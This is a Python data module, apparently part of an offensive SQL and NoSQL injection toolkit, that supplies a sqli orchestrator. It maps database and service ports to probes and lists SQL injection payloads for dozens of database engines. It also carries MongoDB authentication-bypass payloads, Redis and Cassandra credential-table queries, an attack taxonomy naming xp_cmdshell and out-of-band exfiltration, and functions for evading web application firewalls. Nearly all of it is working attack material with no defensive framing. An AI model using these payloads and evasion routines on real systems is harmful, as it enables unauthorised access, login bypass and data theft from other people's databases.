"""
db_matrix.py — расширенная матрица БД, атак и протоколов.
Используется origin_hunter.py и sqli_orchestrator.py.
"""
DB_PORTS = {
    3306:   ("mysql", "handshake"),
    33060:  ("mysqlx", "handshake"),
    5432:   ("postgresql", "SSLRequest"),
    1433:   ("mssql", "TDS"),
    1521:   ("oracle", "TNS"),
    50000:  ("db2", "DRDA"),
    3050:   ("firebird", "handshake"),
    2638:   ("sybase", "TDS"),
    9088:   ("informix", "SQLI"),
    9001:   ("hsqldb", "handshake"),
    8123:   ("clickhouse", "HTTP"),
    9000:   ("clickhouse", "TCP"),
    26257:  ("cockroachdb", "pg-wire"),
    4000:   ("tidb", "mysql-wire"),
    5433:   ("yugabytedb", "pg-wire"),
    2881:   ("oceanbase", "mysql-wire"),
    5434:   ("vertica", "pg-wire"),
    1025:   ("teradata", "TDS"),
    8080:   ("presto", "HTTP"),
    8889:   ("trino", "HTTP"),
    8082:   ("druid", "HTTP"),
    21050:  ("impala", "binary"),
    10000:  ("hive", "thrift"),
    7077:   ("spark", "binary"),
    8563:   ("exasol", "handshake"),
    30013:  ("sap-hana", "binary"),
    27017:  ("mongodb", "isMaster"),
    27018:  ("mongodb", "isMaster"),
    27019:  ("mongodb", "isMaster"),
    5984:   ("couchdb", "HTTP GET /"),
    6984:   ("couchdb", "HTTPS GET /"),
    8091:   ("couchbase", "HTTP /pools"),
    18091:  ("couchbase", "HTTPS /pools"),
    8000:   ("marklogic", "HTTP"),
    2424:   ("orientdb", "binary"),
    2480:   ("orientdb", "HTTP /studio"),
    8529:   ("arangodb", "HTTP /_api/version"),
    8086:   ("influxdb", "HTTP /ping"),
    6379:   ("redis", "PING"),
    6380:   ("redis", "PING"),
    11211:  ("memcached", "version"),
    5701:   ("hazelcast", "binary"),
    8087:   ("riak", "HTTP /ping"),
    2379:   ("etcd", "HTTP /version"),
    8500:   ("consul", "HTTP /v1/status/leader"),
    9042:   ("cassandra", "CQL"),
    9142:   ("cassandra", "CQL"),
    7000:   ("cassandra", "gossip"),
    19042:  ("scylla", "CQL"),
    16000:  ("hbase", "thrift"),
    16010:  ("hbase", "HTTP /master-status"),
    9090:   ("prometheus", "HTTP /-/healthy"),
    8123:   ("clickhouse", "HTTP"),
    4242:   ("opentsdb", "HTTP /api/version"),
    8428:   ("victoriametrics", "HTTP /health"),
    2003:   ("graphite", "plaintext"),
    7474:   ("neo4j", "HTTP /"),
    7687:   ("neo4j", "Bolt"),
    8182:   ("janusgraph", "gremlin"),
    8183:   ("dgraph", "gRPC"),
    9200:   ("elasticsearch", "HTTP GET /"),
    9300:   ("elasticsearch", "transport"),
    9201:   ("opensearch", "HTTP GET /"),
    8983:   ("solr", "HTTP /solr/admin/info/system"),
    9312:   ("sphinx", "binary"),
    7700:   ("meilisearch", "HTTP /health"),
    8108:   ("typesense", "HTTP /health"),
    6333:   ("qdrant", "HTTP /"),
    19530:  ("milvus", "gRPC"),
    5672:   ("rabbitmq", "AMQP"),
    15672:  ("rabbitmq-mgmt", "HTTP /api/overview"),
    9092:   ("kafka", "binary"),
    2181:   ("zookeeper", "binary"),
    4222:   ("nats", "INFO"),
    61616:  ("activemq", "openwire"),
    8161:   ("activemq-mgmt", "HTTP /api/jolokia"),
    2375:   ("docker", "HTTP /version"),
    2376:   ("docker-tls", "HTTPS /version"),
    6443:   ("k8s-api", "HTTPS /version"),
    10250:  ("kubelet", "HTTPS /healthz"),
    445:    ("smb", "SMB"),
    139:    ("smb", "SMB"),
    5900:   ("vnc", "RFB"),
    5985:   ("winrm-http", "HTTP /wsman"),
    5986:   ("winrm-https", "HTTPS /wsman"),
    3389:   ("rdp", "X.224"),
    22:     ("ssh", "banner"),
    23:     ("telnet", "banner"),
}

DETECT_PAYLOADS_EXT = {
    "cockroachdb": [
        "' AND (SELECT pg_sleep(5))--",
        "' OR 1=1 RETURNING 1--",
        "'; SELECT version()--",
    ],
    "tidb": [
        "' AND SLEEP(5)-- -",
        "' AND (SELECT 1 FROM (SELECT SLEEP(5))a)-- -",
        "1' AND SLEEP(5)#",
    ],
    "yugabytedb": [
        "' AND pg_sleep(5)--",
        "' UNION SELECT version()--",
    ],
    "oceanbase": ["' AND SLEEP(5)-- -", "' OR 1=1-- -"],
    "vertica": [
        "' AND 1=(SELECT 1 FROM pg_sleep(5))--",
        "'; SELECT pg_sleep(5)--",
    ],
    "teradata": [
        "' AND 1=(SELECT COUNT(*) FROM dbc.tables)--",
        "'; SELECT 1--",
    ],
    "presto": ["' AND 1=(SELECT 1)--", "' OR 1=1--"],
    "trino": ["' OR 1=1--"],
    "druid": ["' OR 1=1--"],
    "impala": ["' AND 1=1--", "' UNION SELECT version()--"],
    "hive": ["' AND 1=1--", "' OR 1=1--"],
    "spark": ["' OR 1=1--"],
    "databricks": ["' OR 1=1--"],
    "exasol": ["' AND 1=(SELECT 1)--", "'; SELECT 1--"],
    "sap-hana": [
        "' AND 1=(SELECT 1 FROM DUMMY)--",
        "'; SELECT 1 FROM DUMMY--",
    ],
    "neo4j": [
        "' OR 1=1 WITH 1 as a RETURN 0//",
        "' OR 1=1 WITH 1 as a CALL dbms.components() "
        "YIELD name, versions RETURN 0//",
    ],
    "scylla": ["' AND (SELECT * FROM system.local)--"],
    "memcached": ["stats\r\n", "version\r\n", "get key\r\n"],
    "couchbase": ["' OR 1=1--"],
    "dynamodb": [
        "' OR attribute_exists(#u) OR '1'='1",
        "' AND begins_with(#u, 'admin')--",
    ],
    "opensearch": ['{"query":{"match_all":{}}}'],
    "solr": ["*:*", "q=*:*&fq=1=1"],
    "influxdb": ["SELECT * FROM /.*/ WHERE 1=1"],
    "prometheus": ["/api/v1/query?query=up"],
    "qdrant": ['{"vector":[0.1,0.2],"limit":10,"filter":null}'],
    "cassandra": [
        "' AND (SELECT * FROM system.local WHERE key='local')--",
        "'; SELECT release_version FROM system.local--",
    ],
    "couchdb": [
        '{"selector":{"$or":[{"user":{"$gt":null}}]}}',
        '{"selector":{"_id":{"$regex":"^admin"}}}',
    ],
    "elasticsearch": [
        '{"query":{"match_all":{}}}',
        '{"query":{"bool":{"filter":[{"script":{"script":"1==1"}}]}}}',
    ],
}

ERROR_SIGNATURES_EXT = {
    "cockroachdb": ["cockroach", "syntax error at or near", "roachpb"],
    "tidb": ["tidb", "mysql"],
    "yugabytedb": ["yugabyte", "postgresql"],
    "oceanbase": ["oceanbase", "obmysql"],
    "vertica": ["vertica", "vs_"],
    "teradata": ["teradata", "3706", "3807"],
    "presto": ["presto", "trino"],
    "trino": ["trino", "presto"],
    "druid": ["druid"],
    "impala": ["impala", "hive"],
    "hive": ["hive", "semanticexception"],
    "spark": ["spark", "sparksql", "org.apache.spark"],
    "databricks": ["databricks"],
    "exasol": ["exasol", "exa"],
    "sap-hana": ["sap hana", "hdb", "com.sap"],
    "neo4j": [
        "neo4j", "cypher", "invalid input",
        "query syntax error", "neo.clienterror",
    ],
    "scylla": ["scylla", "cassandra"],
    "couchbase": ["couchbase", "n1ql", "couchbaseexception"],
    "dynamodb": ["dynamodb", "validationexception", "com.amazonaws"],
    "memcached": ["CLIENT_ERROR", "SERVER_ERROR", "ERROR"],
    "opensearch": ["opensearch", "elasticsearch"],
    "solr": ["solr", "org.apache.solr", "solrserverexception"],
    "influxdb": ["influxdb", "influxql", "error parsing query"],
    "prometheus": ["prometheus", "promql", "parse error"],
    "qdrant": ["qdrant"],
    "weaviate": ["weaviate"],
    "milvus": ["milvus"],
}

NOSQL_PAYLOADS = {
    "mongodb": {
        "auth-bypass": [
            '{"username": {"$gt": ""}, "password": {"$gt": ""}}',
            '{"username": {"$regex": ".*"}, "password": {"$regex": ".*"}}',
            '{"username": {"$ne": null}, "password": {"$ne": null}}',
        ],
        "url-param": [
            "username[$gt]=&password[$gt]=",
            "username[$regex]=.*&password[$regex]=.*",
            "username[$ne]=x&password[$ne]=x",
        ],
        "where-blind": [
            '{"$where":"function(){var d=new Date();'
            'while(new Date()-d<5000){}; return true;}"}',
        ],
    },
    "redis": {
        "direct": [
            "PING\r\n", "INFO\r\n", "CONFIG GET *\r\n",
        ],
    },
    "elasticsearch": {
        "search": ['{"query":{"match_all":{}}}'],
    },
    "cassandra": {
        "unauth": [
            "SELECT * FROM system.local;",
            "SELECT * FROM system_auth.roles;",
        ],
    },
}

ATTACK_CLASSES = {
    "in-band": {
        "error-based": "вызов ошибки с выводом",
        "union-based": "UNION SELECT",
        "stacked":     "несколько запросов через ;",
    },
    "inferential": {
        "boolean-blind": "true/false в ответе",
        "time-blind":    "задержка в ответе",
        "compression":   "размер/сжатие ответа",
    },
    "out-of-band": {
        "dns-oob":  "DNS на attacker",
        "http-oob": "HTTP на attacker",
        "smb-oob":  "SMB (xp_dirtree)",
    },
    "second-order": {"stored": "сохраняется и срабатывает позже"},
    "stacked-rce": {
        "file-read":  "LOAD_FILE / pg_read_file",
        "file-write": "INTO OUTFILE / COPY TO",
        "os-cmd":     "xp_cmdshell / COPY PROGRAM",
        "udf":        "загрузка UDF",
    },
    "modern": {
        "json-operator": "JSON_EXTRACT, ::jsonb, @>",
        "graphql":       "resolver/filter inj",
        "jwt-kid":       "KID SQLi",
        "orm":           "HQL, Django ORM, Prisma",
        "hpp":           "HTTP Parameter Pollution",
        "xpath":         "XPath injection",
        "ssti":          "SSTI",
    },
    "nosql": {
        "operator-inj": "gt/ne/regex/where",
        "command-inj":  "Redis SLAVEOF/CONFIG",
        "script-inj":   "ES Groovy/Painless",
    },
}

def _case_alt(p):
    return "".join(c.upper() if i % 2 else c.lower()
                   for i, c in enumerate(p))

def _comment_inject(p):
    return (p.replace(" ", "/**/")
             .replace("UNION", "UN/**/ION")
             .replace("SELECT", "SE/**/LECT"))

def _version_comment(p):
    return (p.replace("SELECT", "/*!50000SELECT*/")
             .replace("UNION", "/*!50000UNION*/"))

def _whitespace_alt(p):
    return p.replace(" ", "\t")

def _null_byte(p):
    return p.replace(" ", "%00")

def _charencode(p):
    return "".join(f"%{ord(c):02x}" for c in p)

def _double_urlencode(p):
    from urllib.parse import quote
    return quote(quote(p, safe=""), safe="")

WAF_TECHNIQUES = {
    "case-alt":         _case_alt,
    "comment-inject":   _comment_inject,
    "version-comment":  _version_comment,
    "whitespace-tab":   _whitespace_alt,
    "null-byte":        _null_byte,
    "charencode":       _charencode,
    "double-urlencode": _double_urlencode,
}

NOSQL_DBMS = {
    "mongodb", "redis", "couchdb", "elasticsearch", "cassandra",
    "couchbase", "memcached", "neo4j", "dynamodb", "opensearch",
    "solr", "sphinx", "influxdb", "prometheus", "qdrant",
    "weaviate", "milvus", "orientdb", "arangodb", "dgraph",
    "janusgraph",
}

DB_CATEGORIES = {
    "relational": [
        "mysql", "mariadb", "postgresql", "mssql", "oracle",
        "sqlite", "db2", "firebird", "sybase", "informix",
        "hsqldb", "access", "clickhouse", "snowflake",
        "cockroachdb", "tidb", "yugabytedb", "oceanbase",
        "vertica", "teradata", "presto", "trino", "druid",
        "impala", "hive", "spark", "databricks", "exasol",
        "sap-hana",
    ],
    "document": [
        "mongodb", "couchdb", "couchbase", "marklogic",
        "orientdb", "arangodb",
    ],
    "key-value": [
        "redis", "memcached", "hazelcast", "riak", "etcd",
        "consul", "dynamodb",
    ],
    "columnar": [
        "cassandra", "scylla", "hbase", "clickhouse",
    ],
    "graph": [
        "neo4j", "arangodb", "orientdb", "janusgraph", "dgraph",
    ],
    "search": [
        "elasticsearch", "opensearch", "solr", "sphinx",
        "meilisearch", "typesense",
    ],
    "time-series": [
        "influxdb", "prometheus", "questdb", "opentsdb",
        "victoriametrics", "graphite",
    ],
    "vector": [
        "qdrant", "weaviate", "milvus",
    ],
}
